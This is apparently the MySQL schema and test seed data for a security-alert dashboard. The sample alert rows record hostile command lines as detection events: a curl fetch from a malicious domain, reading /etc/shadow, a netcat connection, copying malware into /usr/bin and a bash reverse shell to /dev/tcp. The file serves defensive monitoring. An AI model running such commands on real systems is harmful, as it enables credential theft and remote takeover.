-- Hawk Eye Security Dashboard Database Schema
-- Compatible with MySQL 5.7+ and MariaDB 10.2+

-- Create database
CREATE DATABASE IF NOT EXISTS hawk_eye CHARACTER SET utf8mb4 COLLATE utf8mb4_unicode_ci;
USE hawk_eye;

-- Alerts table
CREATE TABLE IF NOT EXISTS alerts (
    id INT UNSIGNED AUTO_INCREMENT PRIMARY KEY,
    ts DATETIME NOT NULL,
    priority VARCHAR(20) NOT NULL,
    rule VARCHAR(255) NOT NULL,
    container VARCHAR(255) DEFAULT NULL,
    user VARCHAR(100) DEFAULT NULL,
    file VARCHAR(500) DEFAULT NULL,
    cmdline TEXT DEFAULT NULL,
    raw_json JSON NOT NULL,
    created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
    INDEX idx_ts (ts),
    INDEX idx_priority (priority),
    INDEX idx_container (container),
    INDEX idx_rule (rule),
    INDEX idx_created_at (created_at)
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4 COLLATE=utf8mb4_unicode_ci;

-- Sample seed data (for testing)
INSERT INTO alerts (ts, priority, rule, container, user, file, cmdline, raw_json) VALUES
(
    NOW() - INTERVAL 1 HOUR,
    'Critical',
    'Unauthorized process execution',
    'web-app-prod',
    'root',
    '/usr/bin/curl',
    'curl https://malicious-domain.com/payload',
    JSON_OBJECT(
        'output', 'Critical: Unauthorized process execution in web-app-prod (user=root command=curl https://malicious-domain.com/payload)',
        'priority', 'Critical',
        'rule', 'Unauthorized process execution',
        'time', DATE_FORMAT(NOW() - INTERVAL 1 HOUR, '%Y-%m-%dT%H:%i:%s.000000000Z'),
        'output_fields', JSON_OBJECT(
            'container.name', 'web-app-prod',
            'user.name', 'root',
            'proc.cmdline', 'curl https://malicious-domain.com/payload',
            'fd.name', '/usr/bin/curl'
        )
    )
),
(
    NOW() - INTERVAL 2 HOUR,
    'Warning',
    'Sensitive file opened for reading',
    'db-container',
    'mysql',
    '/etc/shadow',
    'cat /etc/shadow',
    JSON_OBJECT(
        'output', 'Warning: Sensitive file opened in db-container (user=mysql file=/etc/shadow)',
        'priority', 'Warning',
        'rule', 'Sensitive file opened for reading',
        'time', DATE_FORMAT(NOW() - INTERVAL 2 HOUR, '%Y-%m-%dT%H:%i:%s.000000000Z'),
        'output_fields', JSON_OBJECT(
            'container.name', 'db-container',
            'user.name', 'mysql',
            'fd.name', '/etc/shadow',
            'proc.cmdline', 'cat /etc/shadow'
        )
    )
),
(
    NOW() - INTERVAL 3 HOUR,
    'Error',
    'Privilege escalation attempt',
    'api-gateway',
    'www-data',
    '/bin/su',
    'su - root',
    JSON_OBJECT(
        'output', 'Error: Privilege escalation detected in api-gateway (user=www-data command=su - root)',
        'priority', 'Error',
        'rule', 'Privilege escalation attempt',
        'time', DATE_FORMAT(NOW() - INTERVAL 3 HOUR, '%Y-%m-%dT%H:%i:%s.000000000Z'),
        'output_fields', JSON_OBJECT(
            'container.name', 'api-gateway',
            'user.name', 'www-data',
            'proc.cmdline', 'su - root',
            'fd.name', '/bin/su'
        )
    )
),
(
    NOW() - INTERVAL 5 HOUR,
    'Notice',
    'Network connection to suspicious port',
    'backend-service',
    'app',
    NULL,
    'nc 192.168.1.100 4444',
    JSON_OBJECT(
        'output', 'Notice: Outbound connection to suspicious port in backend-service',
        'priority', 'Notice',
        'rule', 'Network connection to suspicious port',
        'time', DATE_FORMAT(NOW() - INTERVAL 5 HOUR, '%Y-%m-%dT%H:%i:%s.000000000Z'),
        'output_fields', JSON_OBJECT(
            'container.name', 'backend-service',
            'user.name', 'app',
            'proc.cmdline', 'nc 192.168.1.100 4444'
        )
    )
),
(
    NOW() - INTERVAL 8 HOUR,
    'Warning',
    'Write below binary directory',
    'web-app-prod',
    'nginx',
    '/usr/bin/malware',
    'cp malware /usr/bin/',
    JSON_OBJECT(
        'output', 'Warning: File written to binary directory in web-app-prod',
        'priority', 'Warning',
        'rule', 'Write below binary directory',
        'time', DATE_FORMAT(NOW() - INTERVAL 8 HOUR, '%Y-%m-%dT%H:%i:%s.000000000Z'),
        'output_fields', JSON_OBJECT(
            'container.name', 'web-app-prod',
            'user.name', 'nginx',
            'fd.name', '/usr/bin/malware',
            'proc.cmdline', 'cp malware /usr/bin/'
        )
    )
),
(
    NOW() - INTERVAL 12 HOUR,
    'Critical',
    'Reverse shell detected',
    'compromised-container',
    'attacker',
    '/dev/tcp/10.0.0.1/1234',
    'bash -i >& /dev/tcp/10.0.0.1/1234 0>&1',
    JSON_OBJECT(
        'output', 'Critical: Reverse shell connection detected in compromised-container',
        'priority', 'Critical',
        'rule', 'Reverse shell detected',
        'time', DATE_FORMAT(NOW() - INTERVAL 12 HOUR, '%Y-%m-%dT%H:%i:%s.000000000Z'),
        'output_fields', JSON_OBJECT(
            'container.name', 'compromised-container',
            'user.name', 'attacker',
            'proc.cmdline', 'bash -i >& /dev/tcp/10.0.0.1/1234 0>&1',
            'fd.name', '/dev/tcp/10.0.0.1/1234'
        )
    )
);
